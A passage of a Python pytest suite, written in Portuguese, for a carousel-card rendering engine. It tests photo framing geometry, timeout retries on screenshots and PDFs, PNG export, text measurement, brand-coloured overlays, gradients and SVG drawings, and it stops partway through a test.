import json
import os
import shutil
import socket
import subprocess
import sys
import threading
from pathlib import Path

import pytest
from PIL import Image, ImageChops

from motor import geometria, projeto

RAIZ = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
SKILL = os.path.join(RAIZ, "plugins", "carrossel-maravi", "skills", "desenhar")
CLI = os.path.join(SKILL, "motor", "cli.py")
BUNDLE = os.path.join(SKILL, "fontes")

PADRAO_ENQ = {"x": 0.5, "y": 0.5, "zoom": 1}


@pytest.fixture(autouse=True)
def _dados(dados):
    """Toda conta de fonte usa a pasta de dados temporária."""
    return dados


# ---------------------------------------------------------------- ajudantes

def _prj(tmp_path, cards, marca=None, nome="prj"):
    pasta = os.path.join(str(tmp_path), nome)
    projeto.gravar(pasta, {"versao": 1, "nome": "teste", "marca": marca or {}, "cards": cards})
    os.makedirs(os.path.join(pasta, "fotos"), exist_ok=True)
    return pasta


def _card(pecas, id="c1", fundo=None):
    c = {"id": id, "papel": "meio", "pecas": pecas}
    if fundo:
        c["fundo"] = fundo
    return c


def _texto(id, t, tam=60, l=400, x=108, y=108, papel="corpo", **kw):
    trecho = {"t": t, "voz": kw.pop("voz", "conversa")}
    for k in ("cor", "marca_texto", "peso"):
        if k in kw:
            trecho[k] = kw.pop(k)
    p = {"id": id, "tipo": "texto", "x": x, "y": y, "l": l, "tam": tam, "papel": papel, "trechos": [trecho]}
    p.update(kw)
    return p


def _imagem(caminho, tam, cor):
    os.makedirs(os.path.dirname(caminho), exist_ok=True)
    Image.new("RGB", tam, cor).save(caminho)


def _perto(px, cor, tol=12):
    return all(abs(a - b) <= tol for a, b in zip(px[:3], cor))


def _medida(medidas, peca):
    (m,) = [m for m in medidas if m["peca"] == peca]
    return m


def _cli(*args):
    env = dict(os.environ)
    return subprocess.run([sys.executable, CLI] + list(args), capture_output=True, encoding="utf-8", env=env)


# ---------------------------------------------------------------- captura sob carga (sem navegador)

class _Estourou(Exception):
    """Faz as vezes do TimeoutError do Playwright (mesmo nome de classe)."""


_Estourou.__name__ = "TimeoutError"


class _CardFalso:
    def __init__(self, falhas, erro=_Estourou):
        self.falhas, self.erro, self.chamadas = falhas, erro, []

    def screenshot(self, **opcoes):
        self.chamadas.append(opcoes)
        if len(self.chamadas) <= self.falhas:
            raise self.erro("Locator.screenshot: Timeout 29653ms exceeded.")
        return b"png"


def _sessao_falsa(card_falso):
    from motor import render
    s = render.Sessao.__new__(render.Sessao)
    s.projeto = {"cards": [{"id": "c%d" % i} for i in range(1, 6)]}
    s._card = lambda pagina, card_id: card_falso
    return s


def test_captura_que_estoura_uma_vez_passa_na_segunda():
    from motor import render
    card = _CardFalso(falhas=1)
    assert _sessao_falsa(card)._capturar(None, "c5", omit_background=True) == b"png"
    assert len(card.chamadas) == 2
    assert all(c["timeout"] == render.TEMPO_CAPTURA_MS >= 120000 for c in card.chamadas)
    assert all(c["omit_background"] for c in card.chamadas)


def test_captura_que_estoura_sempre_da_frase_de_maquina_lenta():
    from motor import render
    card = _CardFalso(falhas=99)
    s = _sessao_falsa(card)
    for metodo in (lambda: s._foto_do_card(None, "c5"), lambda: s._capturar(None, "c5")):
        with pytest.raises(render.ErroRender) as e:
            metodo()
        assert str(e.value) == "o computador está lento: não consegui desenhar o card 5 a tempo; tente de novo"
    assert len(card.chamadas) == 2 * render.TENTATIVAS_CAPTURA


def test_captura_com_outro_erro_nao_tenta_de_novo():
    from motor import render
    card = _CardFalso(falhas=1, erro=RuntimeError)
    with pytest.raises(render.ErroRender) as e:
        _sessao_falsa(card)._foto_do_card(None, "c2")
    assert "não consegui tirar a imagem do card c2" in str(e.value)
    assert len(card.chamadas) == 1


class _PaginaPdfFalsa:
    def __init__(self, falhas_pdf=0, montar_estoura=False):
        self.falhas_pdf, self.montar_estoura, self.pdfs = falhas_pdf, montar_estoura, 0

    def goto(self, url):
        pass

    def evaluate(self, js, args=None):
        if self.montar_estoura:
            raise _Estourou("Page.evaluate: Timeout 30000ms exceeded.")
        return {"ok": True}

    def pdf(self, **opcoes):
        self.pdfs += 1
        if self.pdfs <= self.falhas_pdf:
            raise _Estourou("Page.pdf: Timeout 30000ms exceeded.")


class _ContextoFalso:
    def __init__(self, pagina):
        self.pagina, self.tempo, self.fechado = pagina, None, False

    def set_default_timeout(self, ms):
        self.tempo = ms

    def route(self, *a):
        pass

    def route_web_socket(self, *a):
        pass

    def new_page(self):
        return self.pagina

    def close(self):
        self.fechado = True


def _sessao_pdf_falsa(pagina):
    from motor import render
    s = render.Sessao.__new__(render.Sessao)
    s.projeto, s._css, s._base = {"cards": []}, "", ""
    contexto = _ContextoFalso(pagina)
    s._navegador = type("N", (), {"new_context": lambda self, **k: contexto})()
    return s, contexto


def test_pdf_que_estoura_uma_vez_passa_na_segunda_com_tempo_largo(tmp_path):
    from motor import render
    pagina = _PaginaPdfFalsa(falhas_pdf=1)
    s, contexto = _sessao_pdf_falsa(pagina)
    assert s.imprimir_pdf([], str(tmp_path / "x.pdf")) == {"ok": True}
    assert pagina.pdfs == 2 and contexto.fechado
    assert contexto.tempo == render.TEMPO_PADRAO_MS >= 120000


def test_pdf_que_estoura_sempre_da_frase_de_maquina_lenta(tmp_path):
    from motor import render
    for pagina in (_PaginaPdfFalsa(falhas_pdf=99), _PaginaPdfFalsa(montar_estoura=True)):
        s, contexto = _sessao_pdf_falsa(pagina)
        with pytest.raises(render.ErroRender) as e:
            s.imprimir_pdf([], str(tmp_path / "x.pdf"))
        assert str(e.value) == render.LENTO_PDF and "Timeout" not in str(e.value)
        assert contexto.fechado


# ---------------------------------------------------------------- geometria (sem navegador)

def test_janela_da_foto_cobre():
    sx, sy, sl, sa = geometria.janela_da_foto(4000, 3000, 1080, 1350, PADRAO_ENQ)
    assert (round(sl), round(sa)) == (2400, 3000)
    assert sx == pytest.approx(800)
    assert sy == pytest.approx(0)


def test_janela_respeita_foco_e_borda():
    sx, _, _, _ = geometria.janela_da_foto(4000, 3000, 1080, 1350, {"x": 0, "y": 0.5, "zoom": 1})
    assert sx == 0
    sx, _, _, _ = geometria.janela_da_foto(4000, 3000, 1080, 1350, {"x": 1, "y": 0.5, "zoom": 1})
    assert sx == pytest.approx(4000 - 2400)
    _, _, sl, sa = geometria.janela_da_foto(4000, 3000, 1080, 1350, {"x": 0.5, "y": 0.5, "zoom": 2})
    assert (sl, sa) == (pytest.approx(1200), pytest.approx(1500))


def test_img_para_card_ida_e_volta():
    peca = {"x": 100, "y": 200, "l": 600, "a": 400, "enq": {"x": 0.3, "y": 0.6, "zoom": 1.5}}
    sx, sy, sl, sa = geometria.janela_da_foto(3000, 2000, 600, 400, peca["enq"])
    ret = {"x": sx / 3000, "y": sy / 2000, "l": sl / 3000, "a": sa / 2000}
    x, y, l, a = geometria.img_para_card(ret, 3000, 2000, peca)
    assert (x, y, l, a) == (pytest.approx(100), pytest.approx(200), pytest.approx(600), pytest.approx(400))
    # um ponto no centro da janela cai no centro da peça
    cx, cy = (sx + sl / 2) / 3000, (sy + sa / 2) / 2000
    x, y, l, a = geometria.img_para_card({"x": cx, "y": cy, "l": 0, "a": 0}, 3000, 2000, peca)
    assert (x, y) == (pytest.approx(400), pytest.approx(400))


def test_img_para_card_fora_da_janela_e_none():
    peca = {"x": 0, "y": 0, "l": 1080, "a": 1350, "enq": {"x": 0, "y": 0.5, "zoom": 1}}
    # janela mostra só a parte esquerda da imagem 4000x3000; o canto direito não aparece
    assert geometria.img_para_card({"x": 0.9, "y": 0.1, "l": 0.05, "a": 0.05}, 4000, 3000, peca) is None


def test_img_para_card_aceita_fundo():
    fundo = {"tipo": "foto", "arquivo": "fotos/x.jpg", "enq": PADRAO_ENQ}
    x, y, l, a = geometria.img_para_card({"x": 0, "y": 0, "l": 1, "a": 1}, 1080, 1350, fundo)
    assert (x, y, l, a) == (pytest.approx(0), pytest.approx(0), pytest.approx(1080), pytest.approx(1350))


def test_img_para_card_com_rotacao_devolve_caixa_alinhada():
    peca = {"x": 0, "y": 0, "l": 400, "a": 200, "rot": 90, "enq": PADRAO_ENQ}
    x, y, l, a = geometria.img_para_card({"x": 0, "y": 0, "l": 1, "a": 1}, 400, 200, peca)
    assert (l, a) == (pytest.approx(200), pytest.approx(400))
    assert (x + l / 2, y + a / 2) == (pytest.approx(200), pytest.approx(100))


# ---------------------------------------------------------------- PNG e medição

@pytest.mark.navegador
def test_png_tem_1080_por_1350(tmp_path):
    from motor import render
    pasta = _prj(tmp_path, [_card([_texto("p1", "um")], "c1"), _card([], "c2")])
    os.makedirs(os.path.join(pasta, "exportados"), exist_ok=True)
    velho = os.path.join(pasta, "exportados", "03.png")
    Image.new("RGB", (10, 10)).save(velho)
    saidas = render.png(pasta)
    assert [os.path.basename(s) for s in saidas] == ["01.png", "02.png"]
    assert all(os.path.dirname(s) == os.path.join(pasta, "exportados") for s in saidas)
    assert not os.path.exists(velho)
    for s in saidas:
        with Image.open(s) as im:
            assert im.size == (1080, 1350)


@pytest.mark.navegador
def test_texto_quebra_linha(tmp_path):
    from motor import render
    t = "uma duas tres quatro cinco seis sete oito nove dez onze doze"
    pasta = _prj(tmp_path, [_card([_texto("p1", t, tam=60, l=400)])])
    m = _medida(render.medir(pasta), "p1")
    assert m["linhas"] >= 3
    assert m["estoura"] is False
    assert m["card"] == "c1"
    gravado = projeto.ler(pasta)["cards"][0]["pecas"][0]
    assert gravado["a"] > 150
    assert gravado["a"] == pytest.approx(m["a"], abs=0.5)


@pytest.mark.navegador
def test_altura_cresce_com_tamanho(tmp_path):
    from motor import render
    t = "uma duas tres quatro cinco seis"
    pasta = _prj(tmp_path, [_card([_texto("p1", t, tam=40, l=500), _texto("p2", t, tam=80, l=500, y=600)])])
    med = render.medir(pasta)
    assert _medida(med, "p2")["a"] > _medida(med, "p1")["a"]


@pytest.mark.navegador
def test_cor_de_fundo_aplicada(tmp_path):
    from motor import render
    pasta = _prj(tmp_path, [_card([], fundo={"tipo": "cor", "cor": "#ff0000"})])
    (saida,) = render.png(pasta)
    with Image.open(saida) as im:
        assert _perto(im.convert("RGB").getpixel((10, 10)), (255, 0, 0))


@pytest.mark.navegador
def test_caixa_alta_da_marca(tmp_path):
    from motor import render
    cards = [_card([_texto("p1", "abc", tam=80, l=900, papel="titulo", voz="grita")])]
    alta = _prj(tmp_path, cards, marca={"titulo_caixa": "alta"}, nome="alta")
    normal = _prj(tmp_path, cards, marca={"titulo_caixa": "normal"}, nome="normal")
    assert _medida(render.medir(alta), "p1")["l"] > _medida(render.medir(normal), "p1")["l"]


@pytest.mark.navegador
def test_palavra_maior_que_a_caixa(tmp_path):
    from motor import render
    pasta = _prj(tmp_path, [_card([_texto("p1", "anticonstitucionalissimamente", tam=90, l=300)])])
    assert _medida(render.medir(pasta), "p1")["estoura"] is True


@pytest.mark.navegador
def test_emoji_e_acento_nao_quebram(tmp_path):
    from motor import render
    pasta = _prj(tmp_path, [_card([_texto("p1", "coração 💛 ação", tam=60, l=800)])])
    with render.Sessao(pasta) as s:
        m = _medida(s.medir(), "p1")
        assert m["linhas"] == 1 and m["l"] > 0
        assert len(s.png(str(tmp_path / "saida"))) == 1
        (meio,) = s.png(str(tmp_path / "meio"), escala=0.5, cards=["c1"])
    with Image.open(meio) as im:
        assert im.size == (540, 675)


@pytest.mark.navegador
def test_caminho_com_espaco_e_acento(tmp_path, monkeypatch):
    from motor import render
    # fonte da pessoa numa pasta com espaço e acento
    dados = tmp_path / "dados com espaço ç"
    os.makedirs(str(dados / "fontes"))
    shutil.copy(os.path.join(BUNDLE, "ArchivoBlack-Regular.ttf"), str(dados / "fontes" / "minha fonte é.ttf"))
    monkeypatch.setenv("CARROSSEL_MARAVI_DADOS", str(dados))
    base = tmp_path / "Pasta Exemplo" / "ação 1"
    os.makedirs(str(base))
    marca = {"fontes": {"grita": {"familia": "Archivo Black", "peso": 400}}}
    pasta = _prj(base, [_card([_texto("p1", "olá", voz="grita", papel="titulo")],
                              fundo={"tipo": "foto", "arquivo": "fotos/foto ação.jpg"})], marca=marca)
    _imagem(os.path.join(pasta, "fotos", "foto ação.jpg"), (800, 1000), (0, 0, 255))
    with render.Sessao(pasta) as s:
        (saida,) = s.png(str(tmp_path / "saida"))
        estado = s._pagina().evaluate(
            "() => [...document.fonts].filter(f => f.family.replace(/\"/g, '') === 'Archivo Black').map(f => f.status)")
    assert estado and set(estado) == {"loaded"}
    with Image.open(saida) as im:
        assert _perto(im.convert("RGB").getpixel((540, 675)), (0, 0, 255))


@pytest.mark.navegador
def test_imagem_que_falta_da_erro_claro(tmp_path):
    from motor import render
    pasta = _prj(tmp_path, [_card([], fundo={"tipo": "foto", "arquivo": "fotos/nao existe.jpg"})])
    with pytest.raises(render.ErroRender) as e:
        render.png(pasta)
    assert "nao existe.jpg" in str(e.value)


def test_fonte_faltando_para_com_codigo_3(tmp_path):
    marca = {"fontes": {"grita": {"familia": "Fonte Que Nao Existe", "peso": 700}}}
    pasta = _prj(tmp_path, [_card([_texto("p1", "oi")])], marca=marca)
    for args in (("medir", pasta), ("exportar", pasta, "png")):
        r = _cli(*args)
        assert r.returncode == 3, r.stderr
        assert "falta o arquivo da fonte: Fonte Que Nao Existe" in r.stderr


@pytest.mark.navegador
def test_cli_medir_e_exportar(tmp_path):
    pasta = _prj(tmp_path, [_card([_texto("p1", "oi")])])
    r = _cli("medir", pasta)
    assert r.returncode == 0, r.stderr
    assert json.loads(r.stdout)[0]["peca"] == "p1"
    r = _cli("exportar", pasta, "png")
    assert r.returncode == 0, r.stderr
    assert os.path.exists(os.path.join(pasta, "exportados", "01.png"))


# ---------------------------------------------------------------- fotos e enquadramento

@pytest.mark.navegador
def test_enquadramento_do_js_bate_com_o_python(tmp_path):
    from motor import render
    # metade esquerda vermelha, metade direita azul; a janela é mais estreita que a imagem
    img = Image.new("RGB", (2000, 1000), (255, 0, 0))
    img.paste((0, 0, 255), (1000, 0, 2000, 1000))
    cards = []
    for i, ex in enumerate((0, 0.4)):
        cards.append(_card([], "c%d" % (i + 1),
                           fundo={"tipo": "foto", "arquivo": "fotos/meio.png", "enq": {"x": ex, "y": 0.5, "zoom": 1}}))
    pasta = _prj(tmp_path, cards)
    img.save(os.path.join(pasta, "fotos", "meio.png"))
    saidas = render.png(pasta)
    for card, saida in zip(projeto.ler(pasta)["cards"], saidas):
        sx, _, sl, _ = geometria.janela_da_foto(2000, 1000, 1080, 1350, card["fundo"]["enq"])
        assert sl < 2000
        fronteira = (1000 - sx) * 1080 / sl  # onde a divisa vermelho/azul cai no card
        x, _, l, _ = geometria.img_para_card({"x": 0, "y": 0, "l": 0.5, "a": 1}, 2000, 1000, card["fundo"])
        assert x + l == pytest.approx(min(fronteira, 1080))
        with Image.open(saida) as im:
            im = im.convert("RGB")
            if fronteira >= 1080:
                assert _perto(im.getpixel((1075, 675)), (255, 0, 0))
            else:
                assert _perto(im.getpixel((int(fronteira) - 10, 675)), (255, 0, 0))
                assert _perto(im.getpixel((int(fronteira) + 10, 675)), (0, 0, 255))


@pytest.mark.navegador
def test_tratamento_da_foto(tmp_path):
    from motor import render
    cards = [_card([], "c1", fundo={"tipo": "foto", "arquivo": "fotos/branca.png",
                                   "trat": {"escurecer": 0.5, "degrade": 0, "desfoque": 0}}),
             _card([], "c2", fundo={"tipo": "foto", "arquivo": "fotos/branca.png",
                                   "trat": {"escurecer": 0, "degrade": 1, "desfoque": 0}})]
    pasta = _prj(tmp_path, cards)
    _imagem(os.path.join(pasta, "fotos", "branca.png"), (1080, 1350), (255, 255, 255))
    escuro, degrade = render.png(pasta)
    with Image.open(escuro) as im:
        assert _perto(im.convert("RGB").getpixel((540, 675)), (128, 128, 128), tol=6)
    with Image.open(degrade) as im:
        im = im.convert("RGB")
        assert _perto(im.getpixel((540, 1348)), (0, 0, 0), tol=8)  # base: opacidade 1
        assert _perto(im.getpixel((540, 300)), (255, 255, 255), tol=2)  # acima de 55%: sem degradê


AZUL = "#1040c0"
MARCA_AZUL = {"cores": {"fundo_escuro": AZUL}}


def _branca(pasta):
    _imagem(os.path.join(pasta, "fotos", "branca.png"), (1080, 1350), (255, 255, 255))


def _fundo_branco(**trat):
    return {"tipo": "foto", "arquivo": "fotos/branca.png", "trat": trat}


@pytest.mark.navegador
def test_pelicula_na_cor_da_marca(tmp_path):
    """`trat.cor` pinta a película do escurecer: hex ou nome da paleta, no fundo e na peça foto."""
    from motor import render
    peca = {"id": "p1", "tipo": "foto", "x": 100, "y": 100, "l": 400, "a": 400, "arquivo": "fotos/branca.png",
            "trat": {"escurecer": 1, "cor": "fundo_escuro"}}
    cards = [_card([], "c1", fundo=_fundo_branco(escurecer=0.5, cor=AZUL)),
             _card([], "c2", fundo=_fundo_branco(escurecer=0.5, cor="fundo_escuro")),
             _card([peca], "c3", fundo={"tipo": "cor", "cor": "#ffffff"})]
    pasta = _prj(tmp_path, cards, marca=MARCA_AZUL)
    _branca(pasta)
    (hexa, _), (nome, _), (dentro, fora) = _pixels(render.png(pasta), (300, 300), (800, 800))
    meio_azul = (136, 160, 224)   # branco e #1040c0, meio a meio
    assert _perto(hexa, meio_azul, tol=6), hexa
    assert _perto(nome, meio_azul, tol=6), nome
    assert _perto(dentro, (0x10, 0x40, 0xc0), tol=6) and _perto(fora, (255, 255, 255), tol=2), (dentro, fora)


@pytest.mark.navegador
def test_degrade_na_cor_da_marca(tmp_path):
    from motor import render
    pasta = _prj(tmp_path, [_card([], fundo=_fundo_branco(degrade=1, cor="fundo_escuro"))], marca=MARCA_AZUL)
    _branca(pasta)
    ((pe, meio, alto),) = _pixels(render.png(pasta), (540, 1348), (540, 1000), (540, 300))
    assert _perto(pe, (0x10, 0x40, 0xc0), tol=8), pe
    assert meio[2] > meio[0] + 30 and meio[0] > 0x10 + 30, meio   # no caminho: azulado, mais claro que a base
    assert _perto(alto, (255, 255, 255), tol=2), alto


@pytest.mark.navegador
def test_degrade_parte_da_borda_pedida(tmp_path):
    """`degrade_de` diz a borda de onde a cor parte; ela cobre 55% da dimensão correspondente."""
    from motor import render
    lados = ["baixo", "cima", "esq", "dir"]
    cards = [_card([], "c%d" % i, fundo=_fundo_branco(degrade=1, degrade_de=lado)) for i, lado in enumerate(lados, 1)]
    cards.append(_card([], "c5", fundo=_fundo_branco(degrade=1)))
    pasta = _prj(tmp_path, cards)
    _branca(pasta)
    # a borda de onde parte, um ponto a 30% do caminho, e o primeiro ponto depois dos 55% (742 px na altura, 594 na largura)
    pontos = {"baixo": ((540, 1348), (540, 945), (540, 590)), "cima": ((540, 1), (540, 405), (540, 760)),
              "esq": ((1, 675), (324, 675), (610, 675)), "dir": ((1078, 675), (756, 675), (470, 675))}
    saidas = render.png(pasta)
    for saida, lado in zip(saidas, lados):
        ((borda, caminho, alem),) = _pixels([saida], *pontos[lado])
        assert _perto(borda, (0, 0, 0), tol=8), (lado, borda)
        assert 60 < caminho[0] < 200, (lado, caminho)
        assert _perto(alem, (255, 255, 255), tol=2), (lado, alem)
        # e a borda oposta fica intacta
        oposto = {"baixo": "cima", "cima": "baixo", "esq": "dir", "dir": "esq"}[lado]
        ((longe,),) = _pixels([saida], pontos[oposto][0])
        assert _perto(longe, (255, 255, 255), tol=2), (lado, longe)
    # sem `degrade_de` o degradê parte de baixo (cards em lugares diferentes da página: o pontilhado do
    # degradê muda em 1 nível num ou noutro pixel, então a comparação é por diferença, não byte a byte)
    with Image.open(saidas[0]) as a, Image.open(saidas[4]) as b:
        diferenca = ImageChops.difference(a.convert("RGB"), b.convert("RGB"))
    assert max(maior for _, maior in diferenca.getextrema()) <= 2


@pytest.mark.navegador
def test_degrade_de_lado_na_peca_foto_fica_na_caixa_dela(tmp_path):
    from motor import render
    foto = {"id": "p1", "tipo": "foto", "x": 100, "y": 200, "l": 800, "a": 1000, "arquivo": "fotos/branca.png",
            "trat": {"degrade": 1, "degrade_de": "esq"}}
    pasta = _prj(tmp_path, [_card([foto], fundo={"tipo": "cor", "cor": "#ffffff"})])
    _branca(pasta)
    ((borda, alem, fora),) = _pixels(render.png(pasta), (102, 700), (100 + 460, 700), (50, 700))
    assert _perto(borda, (0, 0, 0), tol=8), borda          # parte da borda esquerda da caixa da foto
    assert _perto(alem, (255, 255, 255), tol=2), alem     # 55% de 800 = 440: depois disso, nada
    assert _perto(fora, (255, 255, 255), tol=2), fora


@pytest.mark.navegador
def test_padrao_escrito_desenha_igual_ao_omitido(tmp_path):
    """`cor: "#000000"` e `degrade_de: "baixo"` escritos no `trat` desenham o mesmo que não escrever nenhum dos dois."""
    from motor import render
    foto = {"id": "p1", "tipo": "foto", "x": 100, "y": 100, "l": 800, "a": 900, "arquivo": "fotos/f.png"}
    trat = {"escurecer": 0.35, "degrade": 0.8}
    com = _prj(tmp_path, [_card([dict(foto, trat=dict(trat, cor="#000000", degrade_de="baixo"))],
                                fundo=_fundo(cor="#000000", degrade_de="baixo", **trat))], nome="com")
    sem = _prj(tmp_path, [_card([dict(foto, trat=trat)], fundo=_fundo(**trat))], nome="sem")
    with open(os.path.join(sem, "projeto.json"), encoding="utf-8") as f:
        d = json.load(f)
    for t in (d["cards"][0]["fundo"]["trat"], d["cards"][0]["pecas"][0]["trat"]):
        assert t.pop("cor") == "#000000" and t.pop("degrade_de") == "baixo"
    with open(os.path.join(sem, "projeto.json"), "w", encoding="utf-8") as f:
        json.dump(d, f)
    for pasta in (com, sem):
        _colorida(os.path.join(pasta, "fotos", "f.png"))
    (a,), (b,) = render.png(com), render.png(sem)
    with Image.open(a) as ia, Image.open(b) as ib:
        assert ia.tobytes() == ib.tobytes()
    with render.Sessao(sem) as s:
        peliculas = s._pagina().evaluate(
            "() => [...document.querySelectorAll('.card .pelicula')].map(e => e.style.background)")
    assert len(peliculas) == 4 and all("rgba(0, 0, 0," in p for p in peliculas), peliculas
    assert sum("to top" in p for p in peliculas) == 2, peliculas


def _projeto_de_antes(pasta, com_os_campos):
    """Escreve à mão um projeto.json como o de antes de `trat.cor` e `trat.degrade_de` existirem (ou com os dois
    escritos no padrão): fundo de foto, peça foto e recorte que herda o tratamento. Não passa pelo `projeto.gravar`."""
    trat = {"escurecer": 0.35, "degrade": 0.8, "desfoque": 0, "saturacao": 1, "contraste": 1, "brilho": 1,
            "realces": 0, "sombras": 0}
    if com_os_campos:
        trat = dict(trat, cor="#000000", degrade_de="baixo")
    enq = {"x": 0.5, "y": 0.5, "zoom": 1}
    janela = {"id": "p1", "tipo": "foto", "x": 100, "y": 100, "l": 800, "a": 900, "rot": 0, "raio": 0,
              "arquivo": "fotos/f.png", "enq": enq, "trat": dict(trat)}
    recorte = {"id": "p2", "tipo": "recorte", "x": 0, "y": 0, "l": 1080, "a": 1350, "rot": 0,
               "arquivo": "fotos/x.jpg", "enq": enq}
    cards = [{"id": "c1", "papel": "meio", "tipo": "", "pecas": [janela],
              "fundo": {"tipo": "foto", "arquivo": "fotos/f.png", "enq": enq, "trat": dict(trat)}},
             {"id": "c2", "papel": "meio", "tipo": "", "pecas": [recorte],
              "fundo": {"tipo": "foto", "arquivo": "fotos/x.jpg", "enq": enq, "trat": dict(trat)}}]
    os.makedirs(os.path.join(pasta, "fotos"))
    with open(os.path.join(pasta, "projeto.json"), "w", encoding="utf-8") as f:
        json.dump({"versao": 1, "nome": "antigo", "formato": {"l": 1080, "a": 1350}, "marca": {}, "conceito": "",
                   "cards": cards}, f)
    _colorida(os.path.join(pasta, "fotos", "f.png"))
    _imagem(os.path.join(pasta, "fotos", "x.jpg"), (540, 675), (200, 120, 60))
    _quadrado(pasta, (200, 120, 60))
    return pasta


@pytest.mark.navegador
def test_projeto_de_antes_dos_campos_novos_desenha_igual(tmp_path):
    """O projeto.json que já estava no disco, sem `cor` nem `degrade_de` em `trat` nenhum, lido pela `Sessao`:
    cada card sai igual, pixel a pixel, ao do mesmo projeto com `cor: "#000000"` e `degrade_de: "baixo"` escritos.
    Vale pro fundo, pra peça foto e pro recorte que herda a película. Desenhar não regrava o arquivo."""
    from motor import render
    antigo = _projeto_de_antes(os.path.join(str(tmp_path), "antigo"), com_os_campos=False)
    escrito = _projeto_de_antes(os.path.join(str(tmp_path), "escrito"), com_os_campos=True)
    with open(os.path.join(antigo, "projeto.json"), "rb") as f:
        no_disco = f.read()
    assert b"degrade_de" not in no_disco and b'"cor"' not in no_disco
    saidas = {}
    for pasta in (antigo, escrito):
        with render.Sessao(pasta) as s:
            saidas[pasta] = s.png(os.path.join(pasta, "exportados"))
    assert len(saidas[antigo]) == len(saidas[escrito]) == 2
    for a, b in zip(saidas[antigo], saidas[escrito]):
        with Image.open(a) as ia, Image.open(b) as ib:
            assert ia.size == (1080, 1350) and ia.tobytes() == ib.tobytes(), os.path.basename(a)
    with Image.open(saidas[antigo][0]) as im:         # e a película está lá: mais escura embaixo que em cima
        im = im.convert("RGB")
        assert sum(im.getpixel((50, 1300))) < sum(im.getpixel((50, 1300 - 1250)))
    with open(os.path.join(antigo, "projeto.json"), "rb") as f:
        assert f.read() == no_disco


# ---------------------------------------------------------------- tipos de peça

@pytest.mark.navegador
def test_forma_pinta_a_cor(tmp_path):
    from motor import render
    forma = {"id": "p1", "tipo": "forma", "forma": "ret", "x": 100, "y": 100, "l": 200, "a": 200, "cor": "#00ff00"}
    pasta = _prj(tmp_path, [_card([forma], fundo={"tipo": "cor", "cor": "#ffffff"})])
    (saida,) = render.png(pasta)
    with Image.open(saida) as im:
        im = im.convert("RGB")
        assert _perto(im.getpixel((200, 200)), (0, 255, 0))
        assert _perto(im.getpixel((350, 200)), (255, 255, 255))


@pytest.mark.navegador
def test_tarja_tamanho_sai_do_texto(tmp_path):
    from motor import render
    texto = {"trechos": [{"t": "abc def", "voz": "conversa"}], "tam": 40, "papel": "detalhe"}
    tarja = {"id": "p1", "tipo": "tarja", "x": 100, "y": 100, "cor": "acento", "pad": {"x": 30, "y": 10},
             "texto": texto}
    solto = dict(texto, id="p2", tipo="texto", x=100, y=600, l=900)
    pasta = _prj(tmp_path, [_card([tarja, solto])])
    med = render.medir(pasta)
    mt, ms = _medida(med, "p1"), _medida(med, "p2")
    assert (mt["x"], mt["y"]) == (pytest.approx(100), pytest.approx(100))
    assert mt["l"] == pytest.approx(ms["l"] + 60, abs=1)
    assert mt["a"] == pytest.approx(ms["a"] + 20, abs=1)
    # tarja automática continua automática: nada de l ou a gravado
    gravada = projeto.ler(pasta)["cards"][0]["pecas"][0]
    assert (gravada["l"], gravada["a"]) == (0, 0)
    projeto.mudar_peca(pasta, "c1", "p1", {"texto": dict(texto, trechos=[{"t": "abc def ghi jkl", "voz": "conversa"}])})
    maior = _medida(render.medir(pasta), "p1")
    assert maior["l"] > mt["l"] + 40
    assert maior["linhas"] == 1


@pytest.mark.navegador
def test_tarja_de_largura_fixa_grava_so_a_altura(tmp_path):
    from motor import render
    texto = {"trechos": [{"t": "uma duas tres quatro cinco seis", "voz": "conversa"}], "tam": 40, "papel": "detalhe"}
    tarja = {"id": "p1", "tipo": "tarja", "x": 100, "y": 100, "l": 300, "cor": "acento", "pad": {"x": 30, "y": 10},
             "texto": texto}
    pasta = _prj(tmp_path, [_card([tarja])])
    m = _medida(render.medir(pasta), "p1")
    assert m["l"] == pytest.approx(300, abs=0.5)
    assert m["linhas"] >= 2
    gravada = projeto.ler(pasta)["cards"][0]["pecas"][0]
    assert gravada["l"] == 300
    assert gravada["a"] > 0 and gravada["a"] == pytest.approx(m["a"], abs=0.5)


@pytest.mark.navegador
def test_espaco_letras_em_em(tmp_path):
    from motor import render
    t = "abcdef"
    pasta = _prj(tmp_path, [_card([_texto("p1", t, tam=100, l=1000),
                                   _texto("p2", t, tam=100, l=1000, y=500, espaco_letras=0.1)])])
    med = render.medir(pasta)
    diferenca = _medida(med, "p2")["l"] - _medida(med, "p1")["l"]
    assert diferenca == pytest.approx(10 * len(t), abs=12)


@pytest.mark.navegador
def test_foto_desfocada_cobre_a_caixa(tmp_path):
    from motor import render
    cor = (30, 60, 90)
    pasta = _prj(tmp_path, [_card([], fundo={"tipo": "foto", "arquivo": "fotos/lisa.png",
                                           "trat": {"escurecer": 0, "degrade": 0, "desfoque": 20}})])
    _imagem(os.path.join(pasta, "fotos", "lisa.png"), (1080, 1350), cor)
    (saida,) = render.png(pasta)
    with Image.open(saida) as im:
        im = im.convert("RGB")
        for ponto in ((0, 0), (1079, 0), (0, 1349), (1079, 1349), (540, 0), (540, 1349), (0, 675), (1079, 675)):
            assert _perto(im.getpixel(ponto), cor, tol=3), ponto


@pytest.mark.navegador
def test_desenho_svg_aparece(tmp_path):
    from motor import render
    svg = '<svg viewBox="0 0 100 100" xmlns="http://www.w3.org/2000/svg"><circle cx="50" cy="50" r="40" fill="#ff0000"/></svg>'
    pasta = _prj(tmp_path, [_card([{"id": "p1", "tipo": "desenho", "x": 200, "y": 200, "l": 400, "a": 400, "svg": svg},
                                   {"id": "p2", "tipo": "desenho", "x": 600, "y": 800, "l": 200, "a": 200,
                                    "arquivo": "fotos/bola.svg"}],
                                  fundo={"tipo": "cor", "cor": "#ffffff"})])
    with open(os.path.join(pasta, "fotos", "bola.svg"), "w", encoding="utf-8") as f:
        f.write(svg.replace("#ff0000", "#0000ff"))
    (saida,) = render.png(pasta)
    with Image.open(saida) as im:
        im = im.convert("RGB")
        assert _perto(im.getpixel((400, 400)), (255, 0, 0))
        assert _perto(im.getpixel((210, 210)), (255, 255, 255))
        assert _perto(im.getpixel((700, 900)), (0, 0, 255))


@pytest.mark.navegador
def test_desenho_que_passa_da_borda_e_cortado_no_card(tmp_path):
    """Elemento espalhado que sangra: a caixa do desenho passa da borda, o que sobra some e nada dá erro."""
    from motor import render
    svg = '<svg viewBox="0 0 100 100" xmlns="http://www.w3.org/2000/svg"><rect width="100" height="100" fill="#ff0000"/></svg>'
